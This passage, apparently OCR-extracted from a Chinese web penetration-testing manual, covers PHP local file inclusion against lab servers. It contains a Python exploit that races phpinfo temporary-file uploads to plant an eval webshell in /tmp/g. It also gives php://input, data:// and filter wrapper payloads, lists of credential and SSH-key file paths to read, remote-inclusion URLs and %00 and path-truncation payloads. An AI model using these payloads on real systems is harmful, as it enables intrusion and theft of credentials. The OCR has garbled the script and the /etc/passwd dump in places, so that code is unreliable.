<body> <form action="http://192.168.0.103/06/phpinfo.php" method="POST" enctype="multipart/form-data"> <h3> Test upload tmp file</h3> <label for $=$ "file">Filename:</label> <input type $=$ "file" name $=$ "file"/><br/> <input type $=$ "submit" name $=$ "submit" value $=$ "Submit"/> </form>   
</body>   
</html> 


Environment


<table><tr><td>Variable</td><td>Value</td></tr><tr><td>APACHE Runs_DIR</td><td>/var/run/apache2</td></tr><tr><td>APACHE_PID_FILE</td><td>/var/run/apache2/apache2.pid</td></tr><tr><td>PATH</td><td>/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin</td></tr><tr><td>APACHE_LOCK_DIR</td><td>/var lock apache2</td></tr><tr><td>LANG</td><td>C</td></tr><tr><td>APACHE Runs_USER</td><td>www-data</td></tr><tr><td>APACHE Runs_GROUP</td><td>www-data</td></tr><tr><td>APACHE_LOG_DIR</td><td>/var/log/apache2</td></tr><tr><td>PWD</td><td>/</td></tr></table>


PHPVariables


<table><tr><td>Variable</td><td>Value</td></tr><tr><td>$_REQUEST[&#x27;submit&#x27;]</td><td>Submit</td></tr><tr><td>$_POST[&#x27;submit&#x27;]</td><td>Submit</td></tr><tr><td>$_FILES[&#x27;file&#x27;]</td><td>Array
{
[name] =&gt; shell.jpg
[type] =&gt; imageJPEG
[tnp_name] =&gt; /tmp/php88ig7d
[error] =&gt; 0
[size] =&gt; 38}</td></tr><tr><td>$_SERVER[&#x27;HTTP_HOST&#x27;]</td><td>192.168.0.103</td></tr><tr><td>$_SERVER[&#x27;HTTP CONNECTION&#x27;]</td><td>keep-alive</td></tr></table>

通过 phpinfo 临时文件 getshell 

php本地包含文件利用脚本 修改利用的路径和文件即可。 

#!/usr/bin/python 

import sys 

import threading 

import socket 

```python
def setup(host, port):
    TAG="Security Test"
    PAYLOAD="" %s\r
<?php file_put_contents('/tmp/g', ':=?eval(\$REQUEST[1])??)?>\r''
REQ1_DATA=""
ContentDisposition: form-data; name="dummyname"; filename="test.txt"\r
Content-Type: text/plain\r
%s
__________________________7dbff1ded0714--\r"''% PAYLOAD
padding="A" * 5000
REQ1=""POST /phpinfo.php?a=""+padding+"'' HTTP/1.1\r
Cookie: PHPSESSION=q24911vfromc1or39t6tvnum42; othercookie="''+padding+"''\r
HTTP_ACCEPT:"''+padding+"''\r
HTTP_USER_AGENT:"''+padding+"''\r
HTTP_ACCEPT LANGUAGE:"''+padding+"''\r
HTTP_PRAGMA:"''+padding+"''\r
Content-Type: multipart/form-data; boundary=
-7dbff1ded0714\r
Content-Length: %s\r
Host: %s\r
\r
%s""%(len(REQ1_DATA), host,Req1_DATA)
#modify this to suit the LFI script
LFIREQ="''GET /lfi.php?file=%s HTTP/1.1\r
User-Agent: Mozilla/4.0\r
Proxy-Connection: Keep-Alive\r
Host: %s\r
\r
\r
____________return (REQ1, TAG, LFIREQ)
def phpInfoLFI(host, port, phpinfoq, offset, lfireq, tag):
    s = socket(socket(AF_INET, socket.SOCK_STREAM)
    s2 = socket(socket(AF_INET, socket.SOCK_STREAM)
    s.connect(host, port)
    s2.connect(host, port))
    s.send(phpinforeq)
    d = ""
while len(d) < offset:
        d += s.recv(offset) 
```

```python
try: i = d.index("[tmp_name] =&gt; ") fn = d[i+17:i+31] except ValueError: return None s2.send(1fireq % (fn, host)) d = s2.recv(4096) s.close() s2.close() if d.find tag != -1: return fn counter=0 class ThreadWorker(threading.Thread): def __init__(self, e, l, m, *args): threading.Thread.__init__(self) self.event = e self.lock = l self.maxattempts = m self.args = args def run(self): global counter while not self.event.is_set(): with self.lock: if counter >= self.maxattempts: return counter+=1 try: x = phpInfoLFI(*self.args) if self.event.is_set(): break if x: print "\nGot it! Shell created in /tmp/g" self.event.set() except socket.error: return 
```

def getOffset(host, port, phpinforeq): 

```python
```
"\"Gets offset of tmp_name in the php output\""
s = socket(socket(AF_INET, socket.SOCK_STREAM)
s.connect((host, port))
s.send(phpinforeq)
d = ""
while True:
    i = s.recv(4096)
    d+=i
    if i ==)):
        break
    # detect the final chunk
    if i.endsWith("0\r\n\r\n"):
        break
s.close()
i = d.find("[tmp_name] &=gt;"]
if i == -1:
    raise ValueError("No php tmp_name in phpinfo output")
print "found %s at %i" % (d[i:i+10], i)
# padded up a bit
return i+256 
```

```python
def main():  
    print "LFI With PHPInfo()"  
    print "-=" * 30  
    if len(sys.argv) < 2:  
        print "Usage: %s host [port] [threads]" % sys.argv[0]  
        sys.exit(1)  
    try:  
        host = socket.gethostbyname(sys.argv[1])  
    except socket.error, e:  
        print "Error with hostname %s: %s" % (sys.argv[1], e)  
        sys.exit(1)  
    port=80  
    try:  
        port = int(sys.argv[2])  
    except ValueError:  
        pass  
    except ValueError, e: 
```

```python
print "Error with port %d: %s" % (sys.argv[2], e)
sys.exit(1)
poolsz=10
try:
    poolsz = int(sys.argv[3])
except ValueError:
    pass
except ValueError, e:
    print "Error with poolsz %d: %s" % (sys.argv[3], e)
sys.exit(1)
print "Getting initial offset..."
reqphp, tag, reqlfi = setup(host, port)
offset = getOffset(host, port, reqphp)
sys stdout.flush()
maxattempts = 1000
e = threading.Event()
l = threading.Lock()
print "Spawning worker pool (%d)..." % poolsz
sys stdout.flush()
tp = []
for i in range(0, poolsz):
    tp.append(ThreadWorker(e, l, maxattempts, host, port, reqphp, offset, reqlfi, tag))
for t in tp:
    t.start()
try:
    while not e.wait(1):
        if e.is_set():
            break
        with l:
            sys stdout.write("%d / %d" % (counter, maxattempts))
            sys stdout.flush()
            if counter >= maxattempts:
                break
print
if e.is_set():
    print "Woot! \m/" 
```

except KeyboardInterrupt: print"\nTelling threads to shutdown...e.set() print"Shuttin'down...for t in tp:t.join() if _name $\equiv$ "main": main() 

具体原理 

在给 PHP发送 POST数据包时，如果数据包里包含文件区块，无论访问的代码中是否有处理文件上传的逻辑， php都会将这个文件保存成一个临时文件（通常是/tmp/php[6个随机字符]），这个临时文件在请求结束后 就会被删除，同时，phpinfo 页面会将当前请求上下文中所有变量都打印出来。但是文件包含漏洞和 phpinfo 页面通常是两个页面，理论上我们需要先发送数据包给 phpinfo页面，然后从返回页面中匹配出临时文件 名，将这个文件名发送给文件包含漏洞页面。 

因为在第一个请求结束时，临时文件就会被删除，第二个请求就无法进行包含。 

但是这并不代表我们没有办法去利用这点上传恶意文件，只要发送足够多的数据，让页面还未反应过来， 就上传我们的恶意文件，然后文件包含： 

1）发送包含了 webshell的上传数据包给 phpinfo，这个数据包的 header，get 等位置一定要塞满垃圾数 据； 

2）phpinfo 这时会将所有数据都打印出来，其中的垃圾数据会将phpinfo 撑得非常大 

3）PHP 默认缓冲区大小是 4096，即 PHP 每次返回 4096 个字节给 socket 连接 

4）所以，我们直接操作原生 socket，每次读取 4096个字节，只要读取到的字符里包含临时文件名，就立 即发送第二个数据包 

5）此时，第一个数据包的 socket连接其实还没有结束，但是 PHP还在继续每次输出 4096个字节，所以临 时文件还未被删除 

6）我们可以利用这个时间差，成功包含临时文件，最后 getshell 

执行 python lfi.py 192.168.0.103 80 

![](image_渗透测试手册WEB安全漏洞/0de2e9cbc122991e737e7bf87ef7140159d4c28ab91f9b79edcfdab8d4eac75c.jpg)


最后我们就可以通过网站的文件包含漏洞去包含执行恶意代码 

![](image_渗透测试手册WEB安全漏洞/0566e7b0c90c01210830f138fb6afbb584d4f781e6c3b88e40a735e11892fe63.jpg)


器★ 

![](image_渗透测试手册WEB安全漏洞/541e17a447b5a41b716d0dd64f7b444507567659407f995a1341cf8cb8cc4396.jpg)


常用网址 

# PHPVersion 7.0.33-0ubuntu0.16.04.16

# Php

<table><tr><td>System</td><td>Linux moonsec 4.15.0-142-generic #146~16.04.1-Ubuntu SMP Tue Apr 13 09:27:15 UTC 2021 x86_64</td></tr><tr><td>Server API</td><td>Apache 2.0 Handler</td></tr><tr><td>Virtual Directory Support</td><td>disabled</td></tr><tr><td>Configuration File (php.ini) Path</td><td>/etc/php/7.0/apache2</td></tr><tr><td>Loaded Configuration File</td><td>/etc/php/7.0/apache2/php.ini</td></tr><tr><td>Scan this dir for additional .ini files</td><td>/etc/php/7.0/apache2/conf.d</td></tr><tr><td>Additional .ini files parsed</td><td>/etc/php/7.0/apache2/conf.d/10-mysqlnd.ini, /etc/php/7.0/apache2/conf.d/10-opcache.ini, /etc.php/7.0/apache2/conf.d/10-dpm.ini, /etc/php/7.0/apache2/conf.d/15-xm.ini, /etc/php/7.0/apache2/conf.d/20-calendar.ini, /etc/php/7.0/apache2/conf.d/20-ctype.ini, /etc/php/7.0/apache2/conf.d/20-curl.ini, /etc/php/7.0/apache2/conf.d/20-dom.ini, /etc/php/7.0/apache2/conf.d/20-exif.ini, /etc/php/7.0/apache2/conf.d/20-fileinfo.ini, /etc/php/7.0/apache2/conf.d/20-ftp.ini, /etc/php/7.0/apache2/conf.d/20-gd.ini, /etc/php/7.0/apache2/conf.d/20-gettext.ini, /etc/php/7.0/apache2/conf.d/20-iconv.ini, /etc/php/7.0/apache2/conf.d/20-json.ini, /etc/php/7.0/apache2/conf.d/20-mbstring.ini, /etc/php/7.0/apache2/conf.d/20-mcrypt.ini, /etc/php/7.0/apache2/conf.d/20-mysqli.ini, /etc/php/7.0/apache2/conf.d/20-pdo_mysqli.ini, /etc/php/7.0/apache2/conf.d/20-phar.ini, /etc/php/7.0/apache2/conf.d/20-posix.ini, /etc/php/7.0/apache2/conf.d/20-readline.ini, /etc/php/7.0/apache2/conf.d/20-shmop.ini, /etc/php/7.0/apache2/conf.d/20-simplexml.ini, /etc/php/7.0/apache2/conf.d/20-sockets.ini, /etc/php/7.0/apache2/conf.d/20-sysvsmsg.ini, /etc/php/7.0/apache2/conf.d/20-sysvsem.ini, /etc/php/7.0/apache2/conf.d/20-sysvshm.ini, /etc/php/7.0/apache2/conf.d/20-tokenizer.ini, /etc/php/7.0/apache2/conf.d/20-wddx.ini, /etc/php/7.0/apache2/conf.d/20-xmreader.ini, /etc/php/7.0/apache2/conf.d/20-xmwriter.ini, /etc/php/7.0/apache2/conf.d/20-xsl.ini</td></tr><tr><td>PHP API</td><td>20151012</td></tr><tr><td>PHP Extension</td><td>20151012</td></tr><tr><td>Zend Extension</td><td>320151012</td></tr><tr><td>Zend Extension Build</td><td>API320151012 NTS</td></tr></table>

# 4.6. 伪协议

file:// — 访问本地文件系统 

http:// — 访问 HTTP(s) 网址 

ftp:// — 访问 FTP(s) URLs 

php:// — 访问各个输入/输出流（I/O streams） 

zlib:// — 压缩流 

data:// — 数据（RFC 2397） 

glob:// — 查找匹配的文件路径模式 

phar:// — PHP 归档 

ssh2:// — Secure Shell 2 

rar:// — RAR 

ogg:// — 音频流 

expect:// — 处理交互式的流 

# php.ini 参数设置

在 php.ini 里有两个重要的参数 allow_url_fopen、allow_url_include。 

allow_url_fopen:默认值是 ON。允许 url 里的封装协议访问文件； 

allow_url_include:默认值是 OFF。不允许包含 url 里的封装协议包含文件； 

各协议的利用条件和方法 

<table><tr><td>协议</td><td>测试PHP版本</td><td>allow_url_fopen</td><td>allow_urlinclude</td><td>用法</td></tr><tr><td>file://</td><td>&gt;=5.2</td><td>off/on</td><td>off/on</td><td>?file=file:///D:/soft/phpStudy/WWW/phpcode.txt</td></tr><tr><td>php://filter</td><td>&gt;=5.2</td><td>off/on</td><td>off/on</td><td>?file=php://filter/read=convert.base64-encode/resource=/index.php</td></tr><tr><td>php://input</td><td>&gt;=5.2</td><td>off/on</td><td>on</td><td>?file=php://input 【POST DATA】 &lt;?php phpinfo(?)&gt;</td></tr><tr><td>zip://</td><td>&gt;=5.2</td><td>off/on</td><td>off/on</td><td>?file=zip:///D:/soft/phpStudy/WWW/file.zip%23phpcode.txt</td></tr><tr><td>compress.bzip2://</td><td>&gt;=5.2</td><td>off/on</td><td>off/on</td><td>?file=compress.bzip2://D:/soft/phpStudy/WWW/file.bz2
【or】
?file=compress.bzip2://file.bz2</td></tr><tr><td>compress.zlib://</td><td>&gt;=5.2</td><td>off/on</td><td>off/on</td><td>?file=compress.zlib://D:/soft/phpStudy/WWW/file.gz
【or】
?file=compress.zlib://file.gz</td></tr><tr><td>data://</td><td>&gt;=5.2</td><td>on</td><td>on</td><td>?file=data:///text/plain,&lt;?php phpinfo(?)&gt; 
【or】
?file=data:///text/plain;base64,PD9waHAgcGhwaW5mbygpPz4=
也可以:
?file=data.text/plain,&lt;?php phpinfo(?)&gt; 
【or】
?file=data.text/plain;base64,PD9waHAgcGhwaW5mbygpPz4=</td></tr></table>

# 4.6.1. php://input

php://input 可以访问请求的原始数据的只读流，将 post 请求的数据当作 php 代码执行。当传入的参数作 为文件名打开时，可以将参数设为 php://input,同时 post 想设置的文件内容，php执行时会将 post内容 当作文件内容。 

注：当 enctype $\mathrel { \mathop : } \stackrel { \prime \prime } { = }$ multipart/form-data"，php://input 是无效的。 

php.ini 条件是 allow_url_fopen $= 0 \mathrm { N }$ allow_url_include=ON 

![](image_渗透测试手册WEB安全漏洞/97947a08fa84406274ade5f9eece13e86a912538944672cefd933d035917bf7d.jpg)


设置请求为 post 请求 在正文输入 php 代码<?php phpinfo();?>提交即可允许 

# 4.6.2. file:// 访问本地文件

在本地包含漏洞里可以使用 file协议，使用 file协议可以读取本地文件 

file:///etc/passwd 

<table><tr><td>root:x:0:0:root/root/bin/bash daemon:x:1:1:daemon:/usr/bin/sbin/nologin bin:x:2:2:bin:/usr/bin/sbin/nologin sys:x:3:3:sys/dev/usr/sbin/nologin syncx:4:65534:sync/bin:/bin/sync
games.x:5:60:games:/usr/games/sbin/nologin manx:6:12:man:/cache/cache/mem/bin/sbin/nologin lpxx:7:7lp:/var/spool/lpd:/usr/bin/sbin/nologin mailx:8:8mail:/var/mail:/usr/bin/slnologin
news:x:9:news/var/spool/news/x/bin/slnolog/noupc:x:10:10:ucp:/var/spool/ucp:/usr/bin/slnolog/nolog proxy:x:13:13:proxy:/bin/sbin/nologn wlogx:33:33:www-data/x:33:33:www-data/var/www/
sbin/nologin backup:x:34:34:backup/var/backups:/usr/bin/nologin listx:38:38: Mailing List Manager:/var/listx:/usr/bin/nologin irrcx:39:39:irccd:/usr/run/ircd:/usr/bin/nologin gnotx:x:41:41:Gnots
Bug-Reporting System (admin):var/lib/gnots:/usr/bin/nologin nobody:x:65534:65534: nobody:nonexistent:/usr/bin/slnolog system-timesyncx:100:102:system Time Synchronization,.../run
system/domain/falsestystem-network:x:101:103:system Network Management,.../run/system/netif:/bin/falsesystem-resolve:x:102:104:system Resolver,.../run/system/resolve:/bin/false system
bus-proxy:x:103:105:system Bus Proxy.../run/system/bio proxy:/104:108:/home/syslog:/bin/false aptx:105:65534:nonexistent:/bin/false messagebus:x:106:110:/var/run/dbus:/bin/false
uuidxx:x:107:111:/run/uuidx:/bin/false lightdmx:x:108:114:Light Display Manager:/var/lb/lightdmx:/bin/false whoopsqx:109:117:/nonexistent:/bin/false avahi-autoipxdx:x:110:119:Avaahi autoip
donant:/var/lab/avahi-autoipd:/var/afahx/avahi a domain/.111:120:Avaahi mDNS daemon/.111:/var/afahx-a domain:/bin/false dmnsqx:x:112:65534:dmsnsqx/.var/lb/misc:/bin/false color:x:113:123:colon
colour management /var/lab/Colour:/var/lb/Colour:/bin/false speech-dispatcher:x:114:29:Speech Dispatcher/.var/lr/speech-dispatcher/.bin/false hlpx:115:7:HPLP system user:x:/var/run/hlpx:/bin/false kerooopsx:x116:65534:Kernel Oops Tracking Daemon/.x:/bin/false pulsex:117:124:PulseAudio daemon/.x:/var/run/pulse:/bin/false rtkit:x:118:126:RealtimeKit...,/proc/bin/false
saned:x:119:127:/var/lb/saned:/bin/false usbmx:x:120:46usbmx daemon/.var/lbusbmx:/bin/false moonesex:1000:1000:moonese.../home/moonese:/bin/bash mysq:x:121:129:MySQL
Server/.nonexistent:/bin/false sshdx:x:122:65534:/var/run/sdnx:/usr/bin/nologin postfixx:x:123:130:/var/spool/postfixx:/bin/false fmaster:x:1001:1001:/home/fmaster:/bin/bash</td></tr></table>

# 读取相对路径文件

http://192.168.0.103/lfi.php?file=./01/php.ini 

![](image_渗透测试手册WEB安全漏洞/d0c1bf074195d442e5c786cd6dbc88ff12203a1d302246b1aa68ccf31ef20817.jpg)


; Thisfile attempts to overwrite theoriginal php.ini file. Doesnt always work. magic_quotes_gpo $=$ Off allow_url_foper $=$ on allow_url_include $=$ or 

# 4.6.3. php://

php:// 用于访问各个输入/输出流（I/O streams），经常使用的是 php://filter 和 php://input 

php://filter 用于读取源码 

php://input 用于执行 php 代码。 

<table><tr><td>协议</td><td>作用</td></tr><tr><td>php://input</td><td>可以访问请求的原始数据的只读流，在POST请求中访问POST的data部分，在enctype=&quot;multipart/form-data&quot;的时候php://input是无效的。</td></tr><tr><td>php://output</td><td>写的数据流，允许以print和echo一样的方式写入到输出缓冲区。</td></tr><tr><td>php://fd</td><td>(&gt;=5.3.6)允许直接访问指定的文件描述符。例如php://fd/3引用了文件描述符3。</td></tr><tr><td>php://memory php://temp</td><td>(&gt;=5.1.0)一个类似文件包装器的数据流，允许读写临时数据。两者的唯一区别是php://memory总是把数据储存在内存中，而php://temp会在内存量达到预定义的限制后（默认是2MB）存入临时文件中。临时文件位置的决定和sys_get_temp_dir()的方式一致。</td></tr><tr><td>php://filter</td><td>(&gt;=5.0.0)一种元封装器，设计用于数据流打开时的筛选过滤应用。对于一体式（all-in-one）的文件函数非常有用，类似readfile()、file()和file_get_contents()，在数据流内容读取之前没有机会应用其他过滤器。</td></tr></table>


php://filter 参数详解


<table><tr><td>参数</td><td>描述</td></tr><tr><td>resource=&lt;要过滤的数据流&gt;</td><td>必须项。它指定了你要筛选过滤的数据流。</td></tr><tr><td>read=&lt;读链的过滤器&gt;</td><td>该参数可选。可以设定一个或多个过滤器名称，以管道符(|)分隔</td></tr><tr><td>write=&lt;写链的筛选列表&gt;</td><td>该参数可选。可以设定一个或多个过滤器名称，以管道符(|)分隔</td></tr><tr><td>&lt;;两个链的过滤器&gt;</td><td>任何没有以 read= 或 write= 作前缀的筛选器列</td></tr><tr><td></td><td>表会视情况应用于读或写链。</td></tr></table>


可用的过滤器列表（4类）


<table><tr><td>字符串过滤器</td><td>作用</td></tr><tr><td>string. rot13</td><td>等同于 str_rot13()，rot13 变换</td></tr><tr><td>string. toupper</td><td>等同于 strtok()，转大写字母</td></tr><tr><td>string. tolower</td><td>等同于 strtok()，转小写字母</td></tr><tr><td>string. strip_tags</td><td>等同于 strip_tags()，去除 html、PHP 语言标签</td></tr></table>

<table><tr><td>转换过滤器</td><td>作用</td></tr><tr><td>convert.base64 encode &amp; convert.base64-decode</td><td>等同于 base64_encode()和 base64decode(),base64编码解码</td></tr><tr><td>bzip2.compress &amp; bzip2.decompress</td><td>bzip2.decompress 同上,在本地文件系统中创建bz2兼容文件的方法。</td></tr></table>

<table><tr><td>加密过滤器</td><td>作用</td></tr><tr><td>mcrypt.*</td><td>libmcrypt 对称加密算法</td></tr><tr><td>mdecrypt.*</td><td>libmcrypt 对称解密算法</td></tr></table>

# 使用协议读取文件源码

php://filter/read=convert.base64-encode/resource=/etc/passwd 

![](image_渗透测试手册WEB安全漏洞/015436f455a0d7f994c9ce54505e00f993a36885ebdfbb3c188105dea118f1ae.jpg)


![](image_渗透测试手册WEB安全漏洞/0e23a96e59505addf6507879da4871bb8f83cc4d8945bedc30b9a29f643033e9.jpg)


dD 

读取文件后再进行 base64解码 

![](image_渗透测试手册WEB安全漏洞/90ae092fb8e8eea231a69fa83a7fcf0e640ee9a75c519b934d21b36d2c877969.jpg)


phar://、zip://、bzip2://、zlib:// 

用于读取压缩文件，zip:// 、 bzip2:// 、 zlib:// 均属于压缩流，可以访问压缩文件中的子文件，更 重要的是不需要指定后缀名，可修改为任意后缀：jpg png gif xxx 等等。 

1、zip://[压缩文件绝对路径] $\% 2 3$ [压缩文件内的子文件名]（#编码为%23） 

http://127.0.0.1/include.php?file=zip://E:\phpStudy\PHPTutorial\WWW\phpinfo.jpg%23phpinfo.tx 

![](image_渗透测试手册WEB安全漏洞/5b3821a26799dd6e809233d98294b23b64c6d65e57a860b34c807910d77e0491.jpg)


![](image_渗透测试手册WEB安全漏洞/fffbf577a50fe9c5a522ad9779e8e97b040b1e17cb50bb86d6c4109cfe4ccfde.jpg)


2、compress.bzip2://file.bz2 

http://127.0.0.1/include.php?file=compress.bzip2://D:/soft/phpStudy/WWW/file.jpg 

http://127.0.0.1/include.php?file=compress.bzip2://./file.jpg 

3、compress.zlib://file.gz 

http://127.0.0.1/include.php?file=compress.zlib://D:/soft/phpStudy/WWW/file.jpg 

http://127.0.0.1/include.php?file=compress.zlib://./file.jpg 

4、phar:// 

http://127.0.0.1/include.php?file=phar://E:/phpStudy/PHPTutorial/WWW/phpinfo.zip/phpinfo.txt 

# data:// 协议

1、data://text/plain, 

http://127.0.0.1/include.php?file=data://text/plain,<?php%20phpinfo();?> 

2、data://text/plain;base64, 

http://127.0.0.1/include.php?file=data://text/plain;base64,PD9waHAgcGhwaW5mbygpOz8%2b 

# 4.7. 文件包含常用路径

包含日志文件 getshell 

/usr/local/apache2/logs/access_log 

/logs/access_log 

/etc/httpd/logs/access_log 

/var/log/httpd/access_log 

读取网站配置文件 

dedecms 数据库配置文件 data/common.inc.php, 

discuz 全局配置文件 config/config_global.php, 

phpcms 配置文件 caches/configs/database.php 

phpwind 配置文件 conf/database.php 

wordpress 配置文件 wp-config.php 

包含系统配置文件 

windows 

C:/boot.ini//查看系统版本 

C:/Windows/System32/inetsrv/MetaBase.xml//IIS 配置文件 

C:/Windows/repairsam//存储系统初次安装的密码 

C:/Program Files/mysql/my.ini//Mysql 配置 

C:/Program Files/mysql/data/mysql/user.MYD//Mysql root 

C:/Windows/php.ini//php 配置信息 

C:/Windows/my.ini//Mysql 配置信息 

linux 

/root/.ssh/authorized_keys 

/root/.ssh/id_rsa 

/root/.ssh/id_ras.keystore 

/root/.ssh/known_hosts 

/etc/passwd 

/etc/shadow 

/etc/my.cnf 

/etc/httpd/conf/httpd.conf 

/root/.bash_history 

/root/.mysql_history 

/proc/self/fd/fd[0-9]*(文件标识符) 

/proc/mounts 

/porc/config.gz 

# 4.8. 包含远程文件

当远程文件开启时，可以包含远程文件到本地执行。当 allow_url_fopen=On allow_url_includ $\scriptstyle \mathsf { \Gamma } = 0 \mathrm { N }$ 两个条件同时为 On允许远程包含文件。 

http://192.168.0.103/lfi.php?file=http://192.168.0.103/shell.txt 

192.168.0.103 设置为远程的 ip 

<table><tr><td>System</td><td>Linux moonsec 4.15.0-142-generic #146-16.04.1-Ubuntu SMP Tue Apr 13 09:27:15 UTC 2021 x86_64</td></tr><tr><td>Server API</td><td>Apache 2.0 Handler</td></tr><tr><td>Virtual Directory Support</td><td>disabled</td></tr><tr><td>Configuration File (php.ini) Path</td><td>/etc/php/7.0/apache2</td></tr><tr><td>Loaded Configuration File</td><td>/etc/php/7.0/apache2/php.ini</td></tr><tr><td>Scan this dir for additional .ini files</td><td>/etc/php/7.0/apache2/conf.d</td></tr><tr><td>Additional .ini files parsed</td><td>/etc/php/7.0/apache2/conf.d/10-mysqld.ini, /etc/php/7.0/apache2/conf.d/10-apache2/conf.d/10-ocache.ini, /etc/php/7.0/apache2/conf.d/15-xm1.ini, /etc/php/7.0/apache2/conf.d/20-calendar.ini, /etc/php/7.0/apache2/conf.d/20-type.ini, /etc/php/7.0/apache2/conf.d/20-curl.ini, /etc/php/7.0/apache2/conf.d/20-dom.ini, /etc/php/7.0/apache2/conf.d/20-exif.ini, /etc/php/7.0/apache2/conf.d/20-fileinfo.ini, /etc/php/7.0/apache2/conf.d/20-ftp.ini, /etc/php/7.0/apache2/conf.d/20-gd.ini, /etc/php/7.0/apache2/conf.d/20-gettext.ini, /etc/php/7.0/apache2/conf.d/20-icov.ini, /etc/php/7.0/apache2/conf.d/20-jason.ini, /etc/php/7.0/apache2/conf.d/20-mbstring.ini, /etc/php/7.0/apache2/conf.d/20-pdo_mysql.ini, /etc/php/7.0/apache2/conf.d/20-phar.ini, /etc/php/7.0/apache2/conf.d/20-posix.ini, /etc/php/7.0/apache2/conf.d/20-readline.ini, /etc/php/7.0/apache2/conf.d/20-shmop.ini, /etc/php/7.0/apache2/conf.d/20-simplexml.ini, /etc/php/7.0/apache2/conf.d/20-sockets.ini, /etc/php/7.0/apache2/conf.d/20-sysshm.ini, /etc/php/7.0/apache2/conf.d/20-tokenizer.ini, /etc/php/7.0/apache2/conf.d/20-wddx.ini, /etc/php/7.0/apache2/conf.d/20-xmlreader.ini, /etc/php/7.0/apache2/conf.d/20-xmwriter.ini, /etc/php/7.0/apache2/conf.d/20-xsl.ini</td></tr><tr><td>PHP API</td><td>20151012</td></tr><tr><td>PHP Extension</td><td>20151012</td></tr><tr><td>Zend Extension</td><td>320151012</td></tr><tr><td>Zend Extension Build</td><td>API320151012,NTS</td></tr><tr><td>PHP Extension Build</td><td>API20151012,NTS</td></tr><tr><td>Debug Build</td><td>no</td></tr></table>

# 4.9. 文件包含截断攻击

文件包含截断攻击，在php 版本小于 5.3.4 允许使用 $\% 0 0$ 截断，在使用 include 等文件包含函数，可以截 断文件名，截断会受 gpc 影响，如果 gpc为 On时， $\% 0 0$ 会被转以成\0截断会失败。 

![](image_渗透测试手册WEB安全漏洞/452da08b86ad044f9b21461ea0721b00979165e42133db0079899c8a2149ea47.jpg)


传入 file 文件名拼接.php 在用 include 引入文件。file 参数可控的会造成漏洞。 

# 4.9.1. 文件包含 $\% 0 0$ 截断

上传带有恶意代码的文件到网站目录，包含引入再进行 00截断。 

当前测试的版本是 php 5.2.17 gpc=off 

![](image_渗透测试手册WEB安全漏洞/757a69d48cfd8479a498f1c72f95291e09080617864e5960ba75219c16921b40.jpg)


![](image_渗透测试手册WEB安全漏洞/79f60695601a89330dbefd0e530bc88b960aeff12930eae3ef5345d4d5d9e83f.jpg)


# PHP Version 5.2.17

# Php

<table><tr><td>System</td><td>Windows NT MOONSEC 6.2 build 9200</td></tr><tr><td>Build Date</td><td>Jan 6 2011 17:34:09</td></tr><tr><td>Configure Command</td><td>cscript /nologo configure.js &quot;--enable-snapshot-build&quot; &quot;--enable-debug-pack&quot; &quot;--with-snapshot-template=d:\php-sdk\snap_5_2\vc6\86\template&quot; &quot;--with- php-build=d:\php-sdk\snap_5_2\vc6\86\php_build&quot; &quot;--disable-zts&quot; &quot;--disable-isapi&quot; &quot;--disable-nsapi&quot; &quot;--with-pdo-oci=D:\php-sdk\Loracle\instantclient10\sdk,shared&quot; &quot;--with-oci8=D:\php-sdk\Loracle\instantclient10\sdk,shared&quot; &quot;--without-pi3web&quot;</td></tr><tr><td>Server API</td><td>CGI/FastCGI</td></tr><tr><td>Virtual Directory Support</td><td>disabled</td></tr><tr><td>Configuration File (php.ini) Path</td><td>C:\WINDOWS</td></tr><tr><td>Loaded Configuration File</td><td>D:\phpstudy_pro\Extensions\php\php5.2.17nts\php.ini</td></tr><tr><td>Scan this dir for additional .ini files</td><td>(none)</td></tr><tr><td>additional .ini files parsed</td><td>(none)</td></tr><tr><td>PHP API</td><td>20041225</td></tr><tr><td>PHP Extension</td><td>20060613</td></tr><tr><td>Zend Extension</td><td>220060519</td></tr><tr><td>Debug Build</td><td>no</td></tr><tr><td>Thread Safety</td><td>disabled</td></tr><tr><td>Zend Memory Manager</td><td>enabled</td></tr><tr><td>IPv6 Support</td><td>enabled</td></tr><tr><td>Registered PHP Streams</td><td>php, file, data, http, ftp, compress,zlib, https, ftps</td></tr><tr><td>Registered</td><td>tcp, udp, ssl, sslv3, sslv2, tls</td></tr></table>

# 4.9.2. 超长文件包含截断

这个合适于 win32 可以使用\.进行截断 和 . 

(php 版本小于 5.2.8 可以成功，linux 需要文件名长于 4096，windows 需要长于 256) 

利用操作系统对目录最大长度限制。 

在 window 下 256 字节 

linux 下 4096 字节 

# 点截断

http://include.moonteam.com/file02.php?file=x.jpg.. 

![](image_渗透测试手册WEB安全漏洞/bc47ae97f25a983a9291558d4cc6f23d0d8773f26faf759d9fe1a8ccdb64ec48.jpg)


![](image_渗透测试手册WEB安全漏洞/5d09f12ac346cfde5a238f2889b5eb6f2caac07fc94bf378ea3092bc1df43e73.jpg)


# /.截断

http://include.moonteam.com/file02.php?file=x.jpg%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e% 2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f %2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2 e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e% 2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f %2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2 e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e% 2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e 

![](image_渗透测试手册WEB安全漏洞/d7d1fa0bd398e7d86657607f8ea4694d5a190cf175a15f8ef8d1161e2a4117bc.jpg)


# 4.9.3. 远程包含截断


适用于远程截断的字符有


